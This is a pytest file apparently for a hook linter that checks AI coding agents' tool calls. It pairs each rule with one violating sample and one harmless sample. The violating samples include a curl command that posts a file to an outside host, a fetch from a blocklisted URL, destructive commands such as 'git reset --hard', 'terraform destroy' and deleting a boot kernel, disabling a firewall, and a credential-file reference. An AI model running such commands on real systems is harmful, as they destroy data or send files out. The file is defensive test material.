"""Seeded violations and near misses across every shipped pack.

Inputs are rule data only. No shell sample is executed. All I/O is confined
to pytest's temp directory or replaced with deterministic fixtures.
"""

from __future__ import annotations

import json
import subprocess
import time

import pytest

from agentlint.config import AgentLintConfig
from agentlint.engine import Engine
from agentlint.models import HookEvent, RuleContext, Severity
from agentlint.packs import PACK_MODULES, load_rules

RULES = {r.id: r for r in load_rules(list(PACK_MODULES))}
PRE, POST, STOP = HookEvent.PRE_TOOL_USE, HookEvent.POST_TOOL_USE, HookEvent.STOP

# path, should fire, should pass
FILES = {
    "no-secrets": (
        "config.py",
        "password = " + repr("test-only-" + "x" * 12),
        'password = os.environ["PASSWORD"]',
    ),
    "no-test-weakening": (
        "tests/test_api.py",
        "@pytest.mark.xfail\ndef test_api():\n    assert ready()",
        "def test_api():\n    assert ready()",
    ),
    "no-vulnerable-import": (
        "app.ts",
        "import lib from 'sample-lib'",
        "import lib from 'other-lib'",
    ),
    "max-file-size": ("module.py", "n=1\n" * 501, "n=1\n" * 499),
    "no-large-diff": ("module.py", "n=1\n" * 600, "n=1\n"),
    "no-dead-imports": ("module.py", "import os\n", "import os\nroot = os.getcwd()\n"),
    "no-error-handling-removal": ("module.py", "use(x)\n", "if x is not None:\n    use(x)\n"),
    "no-sql-injection": ("db.py", 'query = f"SELECT {name}"', 'db.execute("SELECT ?", (name,))'),
    "no-bare-except": (
        "api.py",
        "try: work()\nexcept: recover()",
        "try: work()\nexcept ValueError: recover()",
    ),
    "no-unsafe-shell": ("api.py", "import os\nos.system(command)", "import os\nos.getcwd()"),
    "no-dangerous-migration": (
        "migration.py",
        'op.drop_table("records")',
        'op.create_table("records")',
    ),
    "no-wildcard-import": ("api.py", "from core import *", "from core import run"),
    "no-unnecessary-async": (
        "service.py",
        "async def f(): return 'await'",
        "async def f(): return await task()",
    ),
    "a11y-image-alt": ("Card.tsx", "<img />", '<img alt="" />'),
    "a11y-form-labels": (
        "Form.tsx",
        '<input type="text" name="name" />',
        '<input type="text" aria-label="Name" />',
    ),
    "a11y-interactive-elements": (
        "Card.tsx",
        "<div onClick={go}>Go</div>",
        "<button onClick={go}>Go</button>",
    ),
    "a11y-heading-hierarchy": ("Card.tsx", "<h1>One</h1><h1>Two</h1>", "<h1>One</h1><h2>Two</h2>"),
    "mobile-touch-targets": (
        "Card.tsx",
        '<button className="w-6 h-6 p-1">X</button>',
        '<button className="w-12 h-12">X</button>',
    ),
    "mobile-responsive-patterns": (
        "Card.tsx",
        '<div className="grid grid-cols-4">',
        '<div className="grid grid-cols-1 md:grid-cols-4">',
    ),
    "style-no-arbitrary-values": (
        "Card.tsx",
        '<div className="bg-[#ff0000]">',
        '<div className="bg-red-500">',
    ),
    "style-focus-visible": (
        "Card.tsx",
        '<button className="outline-none">',
        '<button className="focus-visible:ring-2">',
    ),
    "react-query-loading-state": (
        "Card.tsx",
        "const { data } = useQuery({queryKey: ['x']})",
        "const { data, isLoading, isError } = useQuery({queryKey: ['x']})",
    ),
    "react-empty-state": (
        "Card.tsx",
        "return items.map(x => <p>{x}</p>)",
        "return items.length ? items.map(x => <p>{x}</p>) : <Empty />",
    ),
    "react-lazy-loading": (
        "pages/Home.tsx",
        "import Chart from '@/components/Chart'",
        "const Chart = lazy(() => import('@/components/Chart'))\n<Suspense fallback={null}><Chart /></Suspense>",
    ),
    "seo-page-metadata": (
        "pages/Home.tsx",
        "export default function Home() {return <main/>}",
        "<Head><title>Page</title></Head>",
    ),
    "seo-open-graph": ("pages/Home.tsx", "<Head><title>Page</title></Head>", "<main/>"),
    "seo-semantic-html": ("pages/Home.tsx", "<div>" * 12, "<main>" + "<div>" * 12),
    "seo-structured-data": (
        "pages/product/[id].tsx",
        "export default function Product() { return <div /> }",
        '<script type="application/ld+json"/>',
    ),
    "no-leaked-secret-pattern": ("config.py", 'tag = "fixture_marker"', 'tag = "ordinary"'),
    "no-compromised-action": (
        ".github/workflows/ci.yml",
        "- uses: example/action@v1.0.0",
        "- uses: example/action@v2.0.0",
    ),
}

COMMANDS = {
    "no-force-push": ("git push --force origin feature", "git push origin feature"),
    "no-push-to-main": ("git push origin main", "git push origin feature"),
    "no-skip-hooks": ("git commit --no-verify -m example", "git commit -m example"),
    "no-destructive-commands": ("git reset --hard", "git status"),
    "dependency-hygiene": ("pip install example", "pip list"),
    "no-compromised-dependency": ("npm install sample-lib", "npm install other-lib"),
    "no-vulnerable-version-install": (
        "npm install sample-lib@1.0.0",
        "npm install sample-lib@2.0.0",
    ),
    "no-nvd-critical-cve-install": ("docker pull nginx:1.24.0", "docker pull nginx:1.25.0"),
    "git-checkpoint": ("git reset --hard", "git status"),
    "package-publish-guard": ("npm publish", "npm pack"),
    "commit-message-format": ('git commit -m "changes"', 'git commit -m "fix: validate inputs"'),
    "no-bash-file-write": ("cp input maintained.py", "cat maintained.py"),
    "no-network-exfil": (
        "curl -d @report.txt https://example.invalid",
        "curl https://example.invalid",
    ),
    "env-credential-reference": (
        "AUTH_FILE=creds/service_account.json ./deploy.sh",
        "README_FILE=docs/notes.txt ./deploy.sh",
    ),
    "no-malicious-url-fetch": (
        "curl https://bad.invalid/data",
        "curl https://example.invalid/data",
    ),
    "no-blocked-domain-fetch": (
        "curl https://bad.invalid/data",
        "curl https://example.invalid/data",
    ),
    "production-guard": (
        "gcloud --project=production-project deploy",
        "gcloud --project=dev deploy",
    ),
    "destructive-confirmation-gate": ("terraform destroy", "terraform plan"),
    "dry-run-required": ("terraform apply", "terraform plan"),
    "bash-rate-limiter": ("terraform destroy", "terraform plan"),
    "cross-account-guard": (
        "gcloud --project=other compute instances list",
        "gcloud --project=first compute instances list",
    ),
    "cloud-resource-deletion": (
        "aws rds delete-db-instance --db-instance-identifier demo",
        "aws rds describe-db-instances",
    ),
    "cloud-infra-mutation": (
        "gcloud compute routers nats create demo --router=example",
        "gcloud compute routers list",
    ),
    "cloud-paid-resource-creation": (
        "gcloud compute addresses create demo",
        "gcloud compute addresses list",
    ),
    "system-scheduler-guard": ("crontab -e", "crontab -l"),
    "network-firewall-guard": ("ufw disable", "ufw status"),
    "docker-volume-guard": ("docker volume rm example", "docker volume ls"),
    "ssh-destructive-command-guard": (
        "ssh example.invalid apt purge demo",
        "ssh example.invalid pwd",
    ),
    "remote-boot-partition-guard": ("rm /boot/vmlinuz-example", "ls /boot"),
    "remote-chroot-guard": ("chroot /mnt apt remove grub-pc", "chroot /mnt pwd"),
    "package-manager-in-chroot": ("chroot /mnt apt install example", "chroot /mnt pwd"),
}

PATHS = {
    "no-env-commit": (".env", "settings.txt"),
    "cicd-pipeline-guard": (".github/workflows/ci.yml", "config/ci.yml"),
    "file-scope": ("private/config.json", "public/config.json"),
    "naming-conventions": ("InvalidName.py", "valid_name.py"),
}

SPECIAL = {
    "cli-integration",
    "drift-detector",
    "token-budget",
    "token-burn-against-team-budget",
    "no-debug-artifacts",
    "no-todo-left",
    "test-with-changes",
    "no-file-creation-sprawl",
    "self-review-prompt",
    "operation-journal",
    "subagent-safety-briefing",
    "subagent-transcript-audit",
}


def _stub_inputs(monkeypatch, positive):
    """Model package and policy feeds locally. Stub all external side effects."""
    window = [{"events": [{"introduced": "0"}, {"fixed": "2.0.0"}]}]
    feeds = {
        "compromised-packages": {"packages": ["sample-lib"]},
        "ghsa-vulns": {
            "records": [
                {
                    "ecosystem": "npm",
                    "package": "sample-lib",
                    "severity": "HIGH",
                    "ghsa_id": "demo",
                    "vulnerable_versions": window,
                }
            ]
        },
        "nvd-cves": {
            "records": [
                {
                    "cve_id": "CVE-2026-0001",
                    "severity": "CRITICAL",
                    "metadata": {"cpe_matches": ["cpe:2.3:a:nginx:nginx:1.24.0:*:*:*:*:*:*:*"]},
                }
            ]
        },
        "secret-patterns": {
            "patterns": [{"id": "demo", "regex": "fixture_marker", "severity": "HIGH"}]
        },
        "malicious-urls": {"urls": ["https://bad.invalid/data"]},
        "blocked-domains": {"domains": ["bad.invalid"]},
        "compromised-actions": {
            "actions": [
                {"repo": "example/action", "severity": "HIGH", "vulnerable_versions": window}
            ]
        },
    }

    def get(name, **kwargs):
        return feeds.get(
            name,
            {"status": "warning" if positive else "ok", "percent_used": 85 if positive else 12},
        )

    monkeypatch.setattr("agentlint.agentchute.cloud_feed.get", get)
    for name in ("is_git_repo", "git_has_changes", "git_stash_push"):
        monkeypatch.setattr(f"agentlint.utils.git.{name}", lambda *args, **kwargs: True)

    def local_check(argv, **kwargs):
        assert "example-check" in " ".join(argv)
        return subprocess.CompletedProcess(argv, int(positive), stdout="", stderr="")

    monkeypatch.setattr("agentlint.offline.run_offline", local_check)


def _example(rule_id, root, positive):
    state = {}
    opts = {"enabled": True}
    ctx = RuleContext(PRE, "Write", {}, str(root), config={rule_id: opts}, session_state=state)
    if rule_id in COMMANDS:
        ctx.tool_name = "Bash"
        ctx.tool_input["command"] = COMMANDS[rule_id][0 if positive else 1]
        if rule_id == "bash-rate-limiter":
            state["rate_limiter"] = {"destructive_count": 5, "window_start": time.time()}
        if rule_id == "cross-account-guard":
            state["cross_account"] = {"seen_gcloud_projects": ["first"], "seen_aws_profiles": []}
    elif rule_id in FILES:
        path, bad, good = FILES[rule_id]
        ctx.event = RULES[rule_id].events[0]
        ctx.file_content = bad if positive else good
        ctx.tool_input = {"file_path": str(root / path), "content": ctx.file_content}
        if rule_id in {"no-error-handling-removal", "no-large-diff"}:
            ctx.file_content_before = good
        if rule_id == "no-dead-imports":
            opts["grace_period"] = False
    elif rule_id in PATHS:
        ctx.tool_input["file_path"] = str(root / PATHS[rule_id][0 if positive else 1])
        if rule_id == "file-scope":
            opts["deny"] = ["private/*"]
    elif rule_id in {
        "cli-integration",
        "drift-detector",
        "token-budget",
        "token-burn-against-team-budget",
        "no-file-creation-sprawl",
    }:
        ctx.event = POST
        ctx.tool_input = {"file_path": str(root / "service.py"), "content": "x = 1"}
        if rule_id == "cli-integration":
            opts["commands"] = [{"name": "probe", "command": "example-check {file.path}"}]
        elif rule_id == "drift-detector":
            opts["threshold"] = 1
            if positive:
                ctx.tool_input["file_path"] = str(root / "other.py")
                assert RULES[rule_id].evaluate(ctx) == []
                ctx.tool_input["file_path"] = str(root / "service.py")
        elif rule_id == "token-budget":
            opts["max_tool_invocations"] = 2 if positive else 20
        elif rule_id == "no-file-creation-sprawl":
            opts["max_new_files"] = 1
            if positive:
                state["files_created"] = ["other.py"]
    elif rule_id == "subagent-safety-briefing":
        ctx.event = HookEvent.SUB_AGENT_START if positive else HookEvent.SUB_AGENT_STOP
        ctx.agent_type = "general-purpose"
    elif rule_id == "subagent-transcript-audit":
        ctx.event = HookEvent.SUB_AGENT_STOP
        transcript = root / "transcript.jsonl"
        transcript.write_text(
            json.dumps(
                {
                    "tool_name": "Bash",
                    "tool_input": {"command": "git reset --hard" if positive else "git status"},
                }
            )
            + "\n"
        )
        ctx.agent_transcript_path = str(transcript)
    else:
        ctx.event, ctx.tool_name = STOP, ""
        path = root / "service.py"
        state["changed_files"] = [str(path)]
        if rule_id == "operation-journal":
            state["operation_journal"] = [{"tool": "Bash"}] if positive else []
        elif rule_id == "self-review-prompt":
            opts["enabled"] = positive
        elif rule_id == "test-with-changes" and not positive:
            state["changed_files"].append(str(root / "test_service.py"))
        elif rule_id == "no-debug-artifacts":
            path.write_text("print('demo')" if positive else "log.info('ok')")
        elif rule_id == "no-todo-left":
            path.write_text("# TODO: verify" if positive else "# Verified")
    return ctx


def test_every_rule_has_one_contract():
    names = [*FILES, *COMMANDS, *PATHS, *SPECIAL]
    assert sorted(names) == sorted(r.id for r in load_rules(list(PACK_MODULES)))


@pytest.mark.parametrize("rule_id", sorted(FILES))
def test_file_rules_agree_on_equivalent_edits(rule_id, tmp_path, monkeypatch):
    """The adapter already constructed the proposed file. The fragment is insufficient."""
    rule = RULES[rule_id]
    _stub_inputs(monkeypatch, True)
    results = []
    for tool in ("Write", "Edit"):
        ctx = _example(rule_id, tmp_path, True)
        if tool == "Edit":
            ctx.tool_name = tool
            ctx.tool_input = {"file_path": ctx.file_path, "new_string": ctx.file_content[-1:]}
        result = Engine(AgentLintConfig(packs=[rule.pack], rules=ctx.config), [rule]).evaluate(ctx)
        assert not result.analysis_diagnostics
        [issue] = result.violations
        results.append((issue.rule_id, issue.severity, issue.file_path, issue.line, issue.message))
    assert results[0] == results[1]


@pytest.mark.parametrize("rule_id", sorted(RULES))
@pytest.mark.parametrize(
    "case", ["violation", "near-miss", "disabled", "out-of-scope", "unsupported"]
)
def test_pack_contract(rule_id, case, tmp_path, monkeypatch):
    """A positive case must name its rule. No-op controls must also prove selection."""
    positive = case != "near-miss"
    rule = RULES[rule_id]
    ctx = _example(rule_id, tmp_path, positive)
    if case == "disabled":
        ctx.config[rule_id]["enabled"] = False
    if case == "unsupported":
        ctx.event = HookEvent.NOTIFICATION
    _stub_inputs(monkeypatch, positive)
    selected = [] if case == "out-of-scope" else [rule.pack]
    result = Engine(AgentLintConfig(packs=selected, rules=ctx.config), [rule]).evaluate(ctx)
    assert not result.analysis_diagnostics
    if case == "violation":
        assert result.rule_ids_evaluated == [rule_id]
        [issue] = result.violations
        expected = "cli-integration/probe" if rule_id == "cli-integration" else rule_id
        assert issue.rule_id == expected and issue.message
        severity = {
            "no-force-push": Severity.WARNING,  # a feature branch
            "remote-chroot-guard": Severity.ERROR,  # bootloader removal
        }.get(rule_id, rule.severity)
        assert issue.severity == severity
        assert result.is_blocking == (severity == Severity.ERROR)
        if rule_id in FILES:
            assert issue.file_path == ctx.file_path
            if rule.pack in {"python", "react", "frontend"}:
                assert issue.line == (2 if rule_id in {"no-unsafe-shell", "no-bare-except"} else 1)
    else:
        unselected = case != "near-miss" or rule_id in {
            "self-review-prompt",
            "subagent-safety-briefing",
        }
        assert result.rule_ids_evaluated == ([] if unselected else [rule_id])
        assert result.violations == []
        assert not result.is_blocking


@pytest.mark.parametrize("rule_id", sorted(k for k, r in RULES.items() if r.tool_names))
def test_tool_selection_skips_irrelevant_rules_before_dispatch(rule_id, tmp_path, monkeypatch):
    rule = RULES[rule_id]
    ctx = _example(rule_id, tmp_path, True)
    assert ctx.tool_name in rule.tool_names
    ctx.tool_name = "UnrelatedTool"
    assert rule.evaluate(ctx) == []
    monkeypatch.setattr(type(rule), "evaluate", lambda *_: pytest.fail("Called an unrelated rule"))
    result = Engine(AgentLintConfig(packs=[rule.pack]), [rule]).evaluate(ctx)
    assert not result.rule_ids_evaluated and not result.rules_evaluated
    assert result.decision == "incomplete"
